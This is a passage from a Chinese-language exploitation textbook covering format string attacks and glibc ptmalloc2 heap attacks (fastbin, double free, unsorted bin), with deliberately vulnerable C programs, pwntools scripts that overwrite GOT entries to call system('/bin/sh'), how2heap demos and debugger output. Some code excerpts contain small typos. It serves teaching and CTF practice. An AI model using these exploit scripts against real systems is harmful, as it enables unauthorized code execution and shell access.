![](img/506531_1_En_6_Fig13_HTML.png)

图 6.13

栈布局

一旦有了`libc`基地址，就可以计算`system`函数的地址，然后将 GOT 表中的`printf`修改为`system`。下次执行`printf(format)`时，实际上会执行`system(format)`，输入格式字符串为`"/bin/sh"`即可获得 shell。
```python
from pwn import *
elf = ELF('./fsb')
libc = ELF('./libc-2.27.so')
p = process('./fsb')
p.recvuntil('name:')
p.sendline("%17$p%21$p")
p.recvuntil("0x")
addr = int(p.recvuntil('0x')[:-2],16)
base = addr - elf.symbols['_start']
info("base:0x%x", base)
addr = int(p.recvuntil('\n')[:-1],16)
libc_base = addr - libc.symbols['__libc_start_main']-0xe7
info("libc:0x%x", libc_base)
system = libc_base + libc.symbols['system']
info("system:0x%x", system)
ch0 = system&0xffff
ch1 = (((system>>16)&0xffff)-ch0)&0xffff
ch2 = (((system>>32)&0xffff)-(ch0+ch1))&0xffff
payload = "%"+str(ch0)+"c%12$hn"
payload += "%"+str(ch1)+"c%13$hn"
payload += "%"+str(ch2)+"c%14$hn"
payload = payload.ljust(48, 'a')
payload +=p64(base+0x201028)# printf's address in the GOT table
payload +=p64(base+0x201028+2)
payload +=p64(base+0x201028+4)
p.sendline(payload)
p.sendline("/bin/sh\x00")
p.interactive()
```

如果一次输出超过一个`int`类型的字节，`printf`将输出数 GB 的数据，这在攻击远程服务器时可能非常慢或导致管道断裂。因此，脚本将`system`地址（6 字节）分成 3 个字（2 字节）。注意，在 64 位程序中，地址只占用 6 字节，这意味着最高 2 字节必须是`"\x00"`，因此三个地址必须放在有效载荷的末尾。虽然最好通过将它们放在开头来计算偏移量，但`printf`会输出字符串直到`"\x00"`，而地址中的`"\x00"`会截断字符串，之后用于写入地址的占位符将不会生效。

### 6.5.3 当格式字符串不在栈上时




有时输入字符串并未存储在栈上，因此无法直接将地址放置到栈上来控制`printf`的参数，这种情况下利用起来更为复杂。

程序在调用函数时会有诸如`push rbp`入栈或栈上某些指针的操作，栈上会出现大量带有栈地址的指针。很容易找到三个指针`p1`、`p2`和`p3`，形成`p1`指向`p2`、`p2`指向`p3`的情况。我们可以利用`p1`修改`p2`的最低 1 字节，使`p2`指向`p3`指针的 8 字节。这样就能逐字节修改`p3`为任意值，从而间接控制栈上的数据。

示例 6.5
```c
#include<stdio.h>
#include<unistd.h>
void init() {
    setbuf(stdin, 0);
    setbuf(stdout, 0);
    setbuf(stderr, 0);
    return;
}
void fsb(char* format,int n) {
    puts("please input your name:");
    read(0, format, n);
    printf("hello");
    printf(format);
    return;
}
void vuln() {
    char * format = malloc(200);
    for(int i=0; i<30; i++) {
        fsb(format, 200);
    }
    free(format);
    return;
}
int main() {
    init();
    vuln();
    return;
}
```
使用以下命令编译示例 6.5 中的程序。
```bash
gcc fsb.c -o fsb -fstack-protector-all -pie -fPIE -z lazy
```
当我们在`printf`处中断时（图 6.14），保存在`0x7ffffffee030`的指针指向`0x7ffffffee060`，而保存在`0x7ffffffee060`的指针指向`0x7ffffffee080`，这满足了要求。这三个指针分别位于`printf`的第 10、16 和 20 个参数位置。我们可以将`0x7ffffffee080`处的值修改为 GOT 表中`free`函数的地址，然后将函数指针改为`system`的地址。这样，当执行`free(format)`时，实际执行的是`system(format)`，只需输入“/bin/sh”即可获得 shell。

![images/506531_1_En_6_Chapter/506531_1_En_6_Fig14_HTML.png](img/506531_1_En_6_Fig14_HTML.png)

图 6.14

栈布局

完整脚本如下。
```python
from pwn import *
p=process('./fsb2')
libc = ELF('./libc-2.27.so')
elf = ELF('./fsb2')
p.recvuntil('name:')
p.sendline('%10$p%11$p%21$p')
##### 第一步仍然是泄露需要使用的地址。
p.recvuntil('0x')
stack_addr = int(p.recvuntil('0x')[:-2], 16)
addr1 = int(p.recvuntil('0x')[:-2], 16)
base = addr1 - elf.symbols['vuln'] - 0x3f
addr2 = int(p.recvuntil('\n')[:-1], 16)
libc_base = addr2 - libc.symbols['__libc_start_main']-0xe7
info("stack:0x%x", stack_addr)
info("base :0x%x", base)
info("libc :0x%x", libc_base)
p1 = stack_addr-48
p2 = stack_addr
p3 = stack_addr+32
##### 计算这三个指针的地址
free_got = base + elf.got['free']
system = libc_base + libc.symbols['system']
info("system:0x%x", system)
##### 将 p3 覆写为 free_got
for i in range(0, 6):
    x = 5 - i
    off = (p3+x)&0xff
    p.recvuntil('name')
    p.sendline("%"+str(off)+"c%10$hhn"+'\x00'*50)
    # 每次修改 p2 的低字节，使其指向 p3 指针每个字节的地址。
    ch = (free_got>>(x*8))&0xff
    p.recvuntil('name')
    p.sendline("%"+str(ch)+"c%16$hhn"+'\x00'*50)
    # 将 p3 的地址修改为 free_got 地址。
    # 循环结束后，p3 指向 GOT 表中 free 函数的地址。
##### 将 free_got 覆写为 system
for i in range(0,6):
    off = (free_got+i)&0xff
    p.recvuntil('name')
    p.sendline("%"+str(off)+"c%16$hhn"+'\x00'*50)
    ch = (system>>(i*8))&0xff
    p.recvuntil('name')
    p.sendline("%"+str(ch)+"c%20$hhn"+'\x00'*50)
    # 将 free_got_ptr 修改为指向 system 地址。
    # 循环完成后，GOT 表中 free 函数的指针指向 system 函数地址。
for i in range(30-25):
    p.recvuntil('name')
    p.sendline('/bin/sh'+'\x00'*100)
    # 将格式字符串改为"/bin/sh"并执行 system("/bin/sh")
p.interactive()
```

### 6.5.4 格式字符串的一些特殊用途

格式字符串有一些不常用的占位符，例如“%*s”将对应函数参数的值作为宽度，`printf(“%*d”, 3, 1)`将输出“1”。

示例 6.6
```c
#include<stdio.h>
#include<unistd.h>
#include<fcntl.h>
int main() {
    char buf[100];
    long long a=0;
    long long b=0;
    int fp = open("/dev/urandom",O_RDONLY);
    read(fp, &a, 2);
    read(fp, &b, 2);
    close(fp);
    long long num;
    puts("your name:");
    read(0, buf, 100);
    puts("you can guess a number,if you are lucky I will give you a gift:");
    long long *num_ptr = num;
    scanf("%lld", num_ptr);
    printf("hello ");
    printf(buf);
    printf("let me see ...");
    if(a+b == num) {
        puts("you win, I will give you a shell!");
        system("/bin/sh");
    }else {
        puts("you are not lucky enough");
        exit(0);
    }
}
```
如示例 6.6 所示，猜对两个数的和后即可获得 shell。不考虑暴力破解的情况下，虽然格式字符串可以泄露两个数的值，但泄露后我们没有机会修改猜测值，因此必须利用这次机会，直接将`num`填充为`a`和`b`的和，这需要用到“%*”占位符。

当我们在`printf(buf)`处中断时，栈上的数据如图 6.15a 和 b 所示（`0x1b2d`和`0xc8e3`是`printf`的第 8 和第 9 个参数），而`num_ptr`是第 11 个参数。我们可以将`a`和`b`作为输出宽度，输出的字符数就是`a`和`b`的和。然后通过使用“%n”将值写入`num`，即可实现`num==a+b`的效果。

![images/506531_1_En_6_Chapter/506531_1_En_6_Fig15_HTML.png](img/506531_1_En_6_Fig15_HTML.png)

图 6.15

栈布局

脚本如下。
```python
from pwn import *
pay = "%*8$c%*9$c%11$n"
p= process('./fsb3')
p.recvuntil('name')
p.sendline(pay)
p.recvuntil('gift')
p.sendline('1')
p.interactive()
```

### 6.5.5 格式字符串总结

实际上，格式字符串仍然是通过转换为任意地址读写来完成利用的。如果我们能够进行任意地址读写，那么离完成利用就不远了。

有时程序会启用 Fortify 保护机制，使得编译时所有`printf()`都被替换为`__printf_chk()`。两者的区别如下。

*   使用位置参数时，必须使用范围内的所有参数，而不能直接使用位置参数。例如，要使用“%3$x”，必须同时使用“%1$x”和“%2$x”。

*   包含“%n”的格式字符串不能位于可写内存中。

*   在这种情况下，虽然难以写入任意地址，但仍然可以利用任意地址读来泄露信息。

## 6.6 堆

### 6.6.1 什么是堆？

堆（chunk）内存是允许程序在运行时动态分配和使用的内存区域。与栈内存和全局内存相比，堆内存没有固定的生命周期或固定的内存区域，程序可以动态请求和释放不同大小的内存。分配后，只要不执行显式的释放操作，堆内存区域将一直有效。

Glibc 设计了`Ptmalloc2`堆管理器，用于高效的堆内存分配、回收和管理。本节我们将重点分析和利用`Ptmalloc2`的缺陷。这里我们只介绍 Glibc 2.25 版本的基本结构和概念，以及 2.26 版本中添加的新特性。有关堆管理器的更多细节，请参考`Ptmalloc2`源代码。

`Ptmalloc2`堆管理器分配的最基本的内存结构是 chunk。chunk 的基本数据结构如下。
```c
struct malloc_chunk {
  INTERNAL_SIZE_T      mchunk_prev_size;  /* Size of previous chunk (if free).  */
  INTERNAL_SIZE_T      mchunk_size;       /* Size in bytes, including overhead. */

  struct malloc_chunk* fd;         /* double links -- used only if free. */
  struct malloc_chunk* bk;

  /* Only used for large blocks: pointer to next larger size.  */
  struct malloc_chunk* fd_nextsize; /* double links -- used only if free. */
  struct malloc_chunk* bk_nextsize;
};
```



`mchunk_size` 的低三位固定为 0（[810=10002]）。为了充分利用内存空间，`mchunk_size` 的低三位分别存储 `PREV_INUSE`、`IS_MMAPPED` 和 `NON_MAIN_ARENA` 信息。`NON_MAIN_ARENA` 用于记录当前 chunk 是否不属于主线程，1 表示不属于，0 表示属于。`IS_MAPPED` 用于记录当前 chunk 是否由 `mmap` 分配。`PREV_INUSE` 用于记录前一个 chunk 是否已分配，如果与当前 chunk 相邻的 chunk 已被释放，则 `PREV_INUSE` 标志为 0，且 `mchunk_prev_size` 是已释放的相邻 chunk 的大小。堆管理器可以利用此信息找到前一个已释放 chunk 的位置。

堆管理器中有三种形式的 chunk，即已分配 chunk、空闲 chunk 和 top chunk。当用户请求内存时，堆管理器将返回一个结构为 `mchunk_prev_size` + `mchunk_size` + top chunk 的已分配 chunk。`user_memory` 是可供用户使用的内存空间。空闲 chunk 是已分配 chunk 被释放后存在的形式。top chunk 是一个非常大的空闲 chunk，如果用户请求的内存小于 top chunk，则内存空间由 top chunk 分割产生。在 64 位系统上，最小的 chunk 结构为 32（0x20）字节。除非另有说明，本章描述的对象默认为 64 位 Linux 操作系统。

为了高效分配内存并尽可能避免内存碎片，`Ptmalloc2` 将不同大小的空闲 chunk 划分到不同的 bin 结构中，即 Fast Bin、Small Bin、Unsorted Bin 和 Large Bin。

1.  Fast Bin

Fast Bin chunk 的大小为 32 到 128（0x80）字节。如果释放时 chunk 的大小满足此要求，堆管理器会将该 chunk 放入 Fast Bin，并且在释放后不会修改其后一个 chunk 的 `PREV_INUSE` 标志位。不同大小的 Fast Bin 存储在对应大小的单链表结构中，其单链表访问机制是 LIFO（后进先出）。`fd` 指针指向最后添加到 Fast Bin 的 chunk。

2.  Small Bin

Small Bin 存储大小为 32 到 1024（0x400）字节的 chunk，每个 chunk 是一个双向链表结构，不同大小的 chunk 存储在对应的链表中。由于是双向链表结构，其速度比 Fast Bin 慢。链表的访问方式是 FIFO（先进先出）。

3.  Large Bin

大于 1024（0x400）字节的 chunk 使用 Large Bin 管理，与其他 Bin 相比，其结构最复杂且速度最慢。相同大小的 Large Bin 使用 `fd` 和 `bk` 指针连接，不同大小的 Large Bin 使用 `fd_nextsize` 和 `bk_nextsize` 连接，并且不同大小的 Large Bin 使用 `bk_nextsize` 和 `bk_nextsize` 按大小排序连接。

4.  Unsorted Bin

Unsorted Bin 相当于 `Ptmalloc2` 堆管理器的垃圾桶。chunk 被释放后，会被添加到 Unsorted Bin 中，直到下一次分配。当堆管理器的 Unsorted Bin 不为空时，用户对非 Fast Bin 内存的请求将首先从 Unsorted Bin 中搜索，如果找到匹配请求的 chunk（等于或大于），则该 chunk 将被分配或分割。

### 6.6.2 简单堆溢出

堆溢出是最简单、最直接的软件漏洞。在实际软件中，堆通常存储各种结构，堆溢出可以覆盖结构，然后篡改结构信息，常常导致远程代码执行等严重漏洞。什么是堆溢出？溢出后如何利用该漏洞？让我们通过一个简单的例子来可视化说明。

示例 6.6
```c
#include <stdlib.h>
#include <stdio.h>
#include <unistd.h>

struct AAA {
    char buf[0x20];
    void (*func)(char *);
};

void out(char *buf) {
    puts(buf);
}

void vuln() {
    struct AAA *a = malloc(sizeof(struct A));
    a->func = out;
    read(0, a->buf, 0x30);
    a->func(a->buf);
}

void main() {
    vuln();
}
```

在示例 6.6 中，可以发现一个明显的堆溢出。`struct AAA` 中 `buf` 的大小为 32 字节，但读入了 48 字节的字符。过长的字符直接覆盖了结构中的函数指针，进而在调用函数指针时能够劫持程序控制流。

### 6.6.3 利用堆内存漏洞

本节将在源代码级别调试和分析 `Ptmalloc2` 堆管理器中的缺陷，并将解释如何利用这些缺陷进行漏洞利用。本节使用的工具是 `pwndbg`（https://github.com/pwndbg/pwndbg）和 shellphish 团队共享的 `how2heap`（https://github.com/shellphish/how2heap）。读者可以跟随 `how2heap` 中对应缺陷的 CTF 题目进行练习。

#### 6.6.3.1 构建 Glibc 调试环境

以下是在 Ubuntu 16.04 系统上构建 Glibc 源代码调试环境的示例。首先，你需要安装 `pwndbg`，详细的安装教程请参见项目主页。然后下载 Glibc 源代码，你可以直接使用以下命令 `apt install glibc-source` 安装源代码包。之后，你可以在 `/usr/src/glibc` 目录中找到 `glibc-2.23.tar.xz` 文件（见图 6.16），解压该文件即可看到 `glibc-2.23` 源代码。

![images/506531_1_En_6_Chapter/506531_1_En_6_Fig16_HTML.png](img/506531_1_En_6_Fig16_HTML.png)

图 6.16

获取 `glibc-2.23.tar.xz`

在 GDB 中，使用 `dir` 命令设置源代码搜索路径。
```
pwndbg> dir /usr/src/glibc/glibc-2.23/malloc
Source directories searched: /usr/src/glibc/glibc-2.23/malloc:$cdir:$cwd
```
这允许你在源代码级别调试 Glibc 源代码（见图 6.17）。为方便起见，你可以将以下内容添加到 “~/.gdbinit” 中。
```
dir /usr/src/glibc/glibc-2.23/malloc
```

![images/506531_1_En_6_Chapter/506531_1_En_6_Fig17_HTML.png](img/506531_1_En_6_Fig17_HTML.png)

图 6.17

使用 gdb 调试 Glibc 源代码

设置源代码路径后，你就不必在每次启动 GDB 时手动设置。

对于其他 Linux 发行版，你也可以用这种方式构建源代码调试环境。源代码包可以在发行版的官方网站上找到，例如 Ubuntu 16.04 的 libc 源代码在 https://packages.ubuntu.com/xenial/glibc-source。

#### 6.6.3.2 Fast Bin 攻击




##### 第 6.6.1 节将 Fast Bin 描述为一个使用 FD 指针连接的单向链表 LIFO 结构。

在 Glibc 2.25 及更早版本中，一个 chunk 被释放后，首先会判断其大小是否不超过 `global_max_fast`，如果不超过，则将其放入 Fast Bin，否则执行其他操作。以下代码是 Glibc 2.25 中 Ptmalloc2 源码关于 Fast Bin 处理的截取。当 chunk 的大小满足不超过 `global_max_fast` 的条件后，还会判断 chunk 的大小是否超过最小 chunk 且小于系统内存，然后将其添加到对应大小的链表中。

```c
// If less than global max fast, enter Fast Bin processing.
if ((unsigned long)(size) <= (unsigned long)(get_max_fast ())
// If TRIM_FASTBINS set, don't place chunks, bordering top into fastbins
#if TRIM_FASTBINS
&& (chunk_at_offset(p, size) ! = av->top)
#endif)
{
    if (__builtin_expect (chunksize_nomask (chunk_at_offset (p, size)) <= 2 * SIZE_SZ, 0)
        || __builtin_expect (chunksize (chunk_at_offset (p, size)) >= av->system_mem, 0))
    {}
    free_perturb (chunk2mem(p), size - 2 * SIZE_SZ);
    set_fastchunks(av);
    unsigned int idx = fastbin_index(size); // Get the idx in the FastBin of that size.
    fb = &fastbin(av, idx);
    // Atomically link P to its fastbin: P->FD = *FB; *FB = P;
    mchunkptr old = *fb, old2;
    unsigned int old_idx = ~0u;
    do {
        // Check that the top of the bin is not the record we are going to add
        // (i.e., double free)
        // Check if it is double free, but the last free was b, so you can bypass this check.
        if (__builtin_expect (old == p, 0)) {
            errstr = "double free or corruption (fasttop)";
            goto errout;
        }
        /* Check that size of fastbin chunk at the top is the same as
        size of the chunk that we are adding. We can dereference OLD
        only if we have the lock, otherwise it might have already been
        deallocated. See use of OLD_IDX below for the actual check. */
        if (have_lock && old ! = NULL)
            old_idx = fastbin_index(chunksize(old));
        p->fd = old2 = old;
    } while ((old = catomic_compare_and_exchange_val_rel (fb, p, old2)) != old2);
    if (have_lock && old != NULL && __builtin_expect (old_idx != idx, 0)) {
        errstr = "invalid fastbin entry (free)";
        goto errout;
    }
}
```

Fast Bin 的操作并不复杂，首先内存管理器判断请求的大小是否不超过 `global_max_fast`，如果不超过，则从该大小的链表中取出一个 chunk。以下代码验证取出的 chunk 的合法性。chunk 的大小部分必须与应该存储在此链表中的 chunk 的大小部分相同。

```c
if (__builtin_expect (fastbin_index (chunksize (victim)) != idx, 0))
```

换句话说，如果表中存储的是大小为 `0x70` 的 chunk，那么从表中取出的 chunk 的大小也必须是 `0x70`。在确定 chunk 的大小合法后，chunk 被返回（从源码来看，Ptmalloc2 中有许多严格的检查，但其中许多需要开启 `MALLOC_DEBUG` 才能生效。此参数默认关闭，详情请查阅 Ptmalloc2 源码）。

```c
// If less than global max fast, enter Fast Bin processing.
if ((unsigned long) (nb) <= (unsigned long) (get_max_fast ())) {
    idx = fastbin_index (nb);
    mfastbinptr *fb = &fastbin (av, idx); //get fastbin's idx
    mchunkptr pp = *fb;
    do {
        victim = pp;
        if (victim == NULL)
            break;
    } while ((pp = catomic_compare_and_exchange_val_acq(fb, victim->fd, victim)) ! = victim);
    if (victim ! = 0) {
        //Check if the size of the chunk is legal for the table.
        if (__builtin_expect (fastbin_index (chunksize (victim)) != idx, 0)) {
            errstr = "malloc(): memory corruption (fast)";
            errout: malloc_printerr (check_action, errstr, chunk2mem (victim), av);
            return NULL;
        }
        check_remalloced_chunk (av, victim, nb);
        void *p = chunk2mem (victim);
        alloc_perturb (p, bytes);
        return p;
    }
}
```

基于以上源码分析，我们可以得出结论：Ptmalloc2 在处理 Fast Bin 大小的 chunk 时，对 chunk 的合法性检查不多。因此，我们可以利用以下缺陷。

##### 1. 修改 fd 指针

对于已经在 Fast Bin 中的 chunk，我们可以修改其 `fd` 指针，使其指向目标内存，这样下一次分配该大小的 chunk 时，就可以分配到目标内存。然而，在分配 Fast Bin 时，Ptmalloc2 会对 chunk 的大小进行检查，我们可以通过修改目标内存的大小来绕过此检查。

```c
#include <stdlib.h>
#include <stdio.h>
#include <unistd.h>

typedef struct animal {
    char desc[0x8];
    size_t lifetime;
} Animal;

void main(){
    Animal *A = malloc(sizeof(Animal));
    Animal *B = malloc(sizeof(Animal));
    Animal *C = malloc(sizeof(Animal));
    char *target = malloc(0x10);
    memcpy(target, "THIS IS SECRET", 0x10);
    malloc(0x80);
    free(C);
    free(B);
    // overflow from A
    char *payload = "AAAAAAAAAAAAAAAAAAAAAAAA\x21\x00\x00\x00\x00\x00\x00\x00\x60";
    memcpy(A->desc, payload, 0x21);
    Animal *D = malloc(sizeof(Animal));
    Animal *E = malloc(sizeof(Animal));
    write(1, E->desc,0x10);
}
```

##### 2. 修改 fd 指针低位

为了实现分配到目标内存区域，我们需要知道目标内存地址，但由于系统的 ASLR 限制，我们需要通过其他漏洞获取内存地址，这意味着利用时需要额外的漏洞。但是，堆分配在系统偏移中是固定的，分配的堆内存地址相对于堆内存基地址的地址是固定的。通过修改 `fd` 指针的低位，我们可以在没有信息泄露的情况下执行内存重叠攻击。

##### 3. 双重释放链表




正如你在前面释放 Fast Bin 大小内存的源代码中所看到的，`Ptmalloc2` 会验证当前块是否与上一个块相同，如果相同，则存在双重释放。这种验证逻辑很直接，但也容易绕过。我们可以通过先释放 A，然后释放 B，最后再释放 A 来绕过这种验证。双重释放后，Fast Bin 形成一个单向链表环结构，从而实现内存重叠。我们使用 `how2heap` 的代码来解释这个过程。

```c
#include <stdio.h>
#include <stdlib.h>

int main() {
    fprintf(stderr, "This file demonstrates a simple double-free attack with fastbins.\n");
    fprintf(stderr, "Allocating 3 buffers.\n");
    int *a = malloc(8);
    int *b = malloc(8);
    int *c = malloc(8);
    fprintf(stderr, "1st malloc(8): %p\n", a);
    fprintf(stderr, "2nd malloc(8): %p\n", b);
    fprintf(stderr, "3rd malloc(8): %p\n", c);

    fprintf(stderr, "Freeing the first one...\n");
    free(a);
    fprintf(stderr,"If we free %p again,things will crash because %p is at the top of the free list.\n",a,a);
    // free(a);

    fprintf(stderr, "So, instead, we'll free %p.\n", b);
    free(b);

    fprintf(stderr,"Now, we can free %p again, since it's not the head of the free list.\n",a);
    free(a);

    fprintf(stderr, "Now the free list has [ %p, %p, %p ]. If we malloc 3 times, we'll get %p\n",a,b,a,a,a);

    fprintf(stderr, "1st malloc(8): %p\n", malloc(8));
    fprintf(stderr, "2nd malloc(8): %p\n", malloc(8));
    fprintf(stderr, "3rd malloc(8): %p\n", malloc(8));
}
```

首先，经过三次 `malloc` 后，堆上的内存分布如下。

```
pwndbg> x/20gx 0x602000
0x602000: 0x0000000000000000  0x0000000000000021
0x602010: 0x0000000000000000  0x0000000000000000
0x602020: 0x0000000000000000  0x0000000000000021
0x602030: 0x0000000000000000  0x0000000000000000
0x602040: 0x0000000000000000  0x0000000000000021
0x602050: 0x0000000000000000  0x0000000000000000
0x602060: 0x0000000000000000  0x0000000000020fa1
0x602070: 0x0000000000000000  0x0000000000000000
0x602080: 0x0000000000000000  0x0000000000000000
0x602090: 0x0000000000000000  0x0000000000000000
```

释放 `b` 后，堆上的内存分布如下。

```
pwndbg> fastbins
fastbins
0x20: 0x602020 —▸ 0x602000 ◂— 0x0
0x30: 0x0
0x40: 0x0
0x50: 0x0
0x60: 0x0
0x70: 0x0
0x80: 0x0
pwndbg>
```

再次释放 `A`，这次在 `free` 函数上设置一个断点。

```
pwndbg> b free
Breakpoint 2 at 0x7ffff7a914f0: free. (2 locations)
0x50: 0x0
```

完成释放操作后，你可以看到该块已被添加到 fastbins 单链表中。

```
pwndbg> fastbins
fastbins
0x20: 0x602020 —▸ 0x602000 ◂— 0x602020 /* ' `' */
0x30: 0x0
0x40: 0x0
0x50: 0x0
0x60: 0x0
0x70: 0x0
0x80: 0x0
pwndbg>
```

## 6.6.3.3 Unsorted Bin 列表

### Global Max Fast

`Global Max Fast` 是决定使用 Fast Bin 管理的块的最大值，即 `Ptmalloc2` 会将所有小于它的块视为 Fast Bin。由于 Fast Bin 的单链表特性以及对 Fast Bin 的单一检查，我们可以轻松绕过检查并利用该漏洞。通常，重写 `Global Max Fast` 会使漏洞利用变得更容易和更直接。

仔细查看 `Ptmalloc2` 的源代码可以发现，在获取相应大小的 Fast Bin 链表时，它是基于当前大小获得的 `idx` 值，然后在当前 arena 的 `fastbinsY` 数据中查找。

```c
#define fastbin(ar_ptr, idx) ((ar_ptr)->fastbinsY[idx])
```

fastbin 的 `idx` 是根据大小计算的，如果大小变大，`idx` 的值也会变大。

```c
#define fastbin_index(sz) ((((unsigned int) (sz)) >> (SIZE_SZ == 8 ? 4 : 3))) - 2)
```

`malloc_state` 结构体定义如下，`fastbinsY` 数组的大小是固定的。也就是说，如果我们重写 `Global Max Fast` 以允许堆管理器使用 Fast Bin 管理比原始块更大的块，`fastbinsY` 数组将会发生数组溢出。`arena` 的位置位于 `glibc` 的 `bss` 段中，这意味着我们可以利用重写 `Global Max Fast` 来处理特定大小的块，进而允许我们在 `arena` 之后的任何地址写入堆地址。

```c
#define MAX_FAST_SIZE     (80 * SIZE_SZ / 4)
#define NFASTBINS  (fastbin_index (request2size (MAX_FAST_SIZE)) + 1)

struct malloc_state
{
  /* Serialize access.  */
  __libc_lock_define (, mutex);

  /* Flags (formerly in max_fast).  */
  int flags;

  /* Fastbins */
  mfastbinptr fastbinsY[NFASTBINS];

  /* Base of the topmost chunk -- not otherwise kept in a bin */
  mchunkptr top;

  /* The remainder from the most recent split of a small request */
  mchunkptr last_remainder;

  /* Normal bins packed as described above */
  mchunkptr bins[NBINS * 2 - 2];

  /* Bitmap of bins */
  unsigned int binmap[BINMAPSIZE];

  /* Linked list */
  struct malloc_state *next;

  /* Linked list for free arenas.  Access to this field is serialized
     by free_list_lock in arena.c.  */
  struct malloc_state *next_free;

  /* Number of threads attached to this arena.  0 if the arena is on the free list.
     Access to this field is serialized by free_list_lock in arena.c.  */
  INTERNAL_SIZE_T attached_threads;

  /* Memory allocated from the system in this arena.  */
  INTERNAL_SIZE_T system_mem;
  INTERNAL_SIZE_T max_system_mem;
};
```

尽管只能写入堆地址的限制相对较大，但如果我们能控制 Fast Bin 的 `fd` 指针，就可以实现任意地址写入。



如果 chunk 不在 Fast Bin 的范围内，它在被释放后会首先被放入 Unsorted Bin。如果它不属于 Small Bin 的大小，并且在 Small Bin 中没有找到合适的 chunk，就会从 Unsorted Bin 中进行搜索。Unsorted Bin 是一个双向链表结构，如果找到完全匹配的 chunk，它会将其分割并重新挂载。Unsorted Bin 的查找过程没有严格的检查，因此我们可以向 Unsorted List 中插入一个伪造的 chunk，以混淆 Ptmalloc2 管理器，并将其分配到我们想要的目标内存中。以下来自 how2heap 项目的文件 `unsorted_bin_into_stack.c` 解释了这种攻击。

```c
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>

int main() {
    intptr_t stack_buffer[4] = {0};

    fprintf(stderr, "Allocating the victim chunk\n");
    intptr_t* victim = malloc(0x100);

    fprintf(stderr, "Allocating another chunk to avoid consolidating the top chunk with the small one during the free()\n");
    intptr_t* p1 = malloc(0x100);

    fprintf(stderr, "Freeing the chunk %p, it will be inserted in the unsorted bin\n", victim);
    free(victim);

    fprintf(stderr, "Create a fake chunk on the stack");
    fprintf(stderr, "Set size for next allocation and the bk pointer to any writable address");
    stack_buffer[1] = 0x100 + 0x10;
    stack_buffer[3] = (intptr_t)stack_buffer;

    // ------------VULNERABILITY -----------
    fprintf(stderr, "Now emulating a vulnerability that can overwrite the victim->size and victim->bk pointer\n");
    fprintf(stderr, "Size should be different from the next request size to return fake_chunk and need to pass the check 2*SIZE_SZ (> 16 on x64) && < av->system_mem\n");
    victim[-1] = 32;
    victim[1] = (intptr_t)stack_buffer; // victim->bk is pointing to stack
    // ------------------------------------

    fprintf(stderr, "Now next malloc will return the region of our fake chunk: %p\n", &stack_buffer[2]);
    fprintf(stderr, "malloc(0x100): %p\n", malloc(0x100));
}
```

通过调试观察到，在执行 `free(victim)` 时，Unsorted Bin 的内存已经存在于堆管理器中。

```
pwndbg> unsortedbin
unsortedbin
all: 0x602000 —▸ 0x7ffff7dd1b78 (main_arena+88) ◂— 0x602000
```

继续单步执行到第 30 行，此时 `victim` 的内存布局如下。

```
pwndbg> x/20gx 0x602000
0x602000: 0x0000000000000000 0x0000000000000020
0x602010: 0x00007ffff7dd1b78 0x00007fffffffe3d0
```

`fd` 指针指向 `main_arena` 的地址，而 `bk` 指向目标栈地址。目标栈地址的内存布局如下。

```
pwndbg> x/20gx 0x00007fffffffe3d0
0x7fffffffe3d0: 0x0000000000000000 0x0000000000000110
0x7fffffffe3e0: 0x0000000000000000 0x00007fffffffe3d0
```

其大小为 `0x110`，`fd` 为空，`bk` 指向其自身的 chunk 地址。我们在 `_int_malloc` 函数上设置断点。

```
pwndbg> b _int_malloc
```

跳过无关代码，直接查看处理 Unsorted Bin 部分的代码。

```c
for (;;) {
    int iters = 0;
    // Process the loop of unsorted bin, first get the first chunk in the chain table.
    while ((victim = unsorted_chunks (av)->bk) != unsorted_chunks (av)) {
        bck = victim->bk; // bck is the second chunk
        // Determine if victim is legal or not.
        if (__builtin_expect (chunksize_nomask (victim) <= 2 * SIZE_SZ, 0)
            || __builtin_expect (chunksize_nomask (victim) > av->system_mem, 0))
            malloc_printerr (check_action, "malloc(): memory corruption", chunk2mem (victim), av);

        size = chunksize (victim);

        /* If a small request, try to use last remainder if it is the only chunk in
           unsorted bin. This helps promote locality for runs of consecutive small
           requests. This is the only exception to best-fit, and applies only when
           there is no exact fit for a small chunk. */
        if (in_smallbin_range (nb) && bck == unsorted_chunks (av) && victim == av->last_remainder && (unsigned long) (size) > (unsigned long) (nb + MINSIZE)) {
            /* split and reattach remainder */
            remainder_size = size - nb;
            remainder = chunk_at_offset (victim, nb);
            unsorted_chunks (av)->bk = unsorted_chunks (av)->fd = remainder;
            av->last_remainder = remainder;
            remainder->bk = remainder->fd = unsorted_chunks (av);
            if (!in_smallbin_range (reminder_size)) {
                remainder->fd_nextsize = NULL;
                remainder->bk_nextsize = NULL;
            }
            set_head(victim, nb | PREV_INUSE | (av != &main_arena ? NON_MAIN_ARENA : 0));
            set_head(remainder, remainder_size | PREV_INUSE);
            set_foot(remainder, remainder_size);
            check_malloced_chunk(av, victim, nb);
            void *p = chunk2mem (victim);
            alloc_perturb (p, bytes);
            return p;
        }

        /* remove from unsorted list */
        unsorted_chunks(av)->bk = bck;
        bck->fd = unsorted_chunks (av);

        /* Take now instead of binning if exact fit */
        // If the size matches exactly, return the chunk.
        if (size == nb) {
            set_inuse_bit_at_offset(victim, size);
            if (av != &main_arena)
                set_non_main_arena(victim);
            check_malloced_chunk(av, victim, nb);
            void *p = chunk2mem(victim);
            alloc_perturb (p, bytes);
            return p;
        }

        /* place chunk in bin */
        // Process the chunk in the unsorted bin, depending on its size, and put it into the corresponding bin.
        if (in_smallbin_range (size)) {
            victim_index = smallbin_index (size);
            bck = bin_at (av, victim_index);
            fwd = bck->fd;
        } else {
            // Process large bin....
        }

        // Insert double-linked table
        mark_bin (av, victim_index);
        victim->bk = bck;
        victim->fd = fwd;
        fwd->bk = victim;
        bck->fd = victim;

        #define MAX_ITERS 10000
        if (++iters >= MAX_ITERS)
            break;
    }
}
```

其中你可以看到：

```c
while ((victim = unsorted_chunks (av)->bk) != unsorted_chunks (av))
```

首先，获取 unsorted bin 链表中的第一个 chunk；我们这里得到的 `victim` 就是我们最初 `free` 的那个。

```
pwndbg> print victim
$1 = (mchunkptr) 0x602000
```

根据 `bck = victim->bk`，我们知道 `bck` 是目标栈地址，这可以在 GDB 中看到。

```
pwndbg> print bck
$2 = (mchunkptr) 0x7fffffe3d0
```

继续执行。

```c
if (in_smallbin_range (nb) && bck == unsorted_chunks (av) && victim == av->last_remainder && (unsigned long) (size) > (unsigned long) (nb + MINSIZE))
```

由于 `victim` 不是 `last_remainder` 且 `size` 不满足条件，因此不会进入此分支。

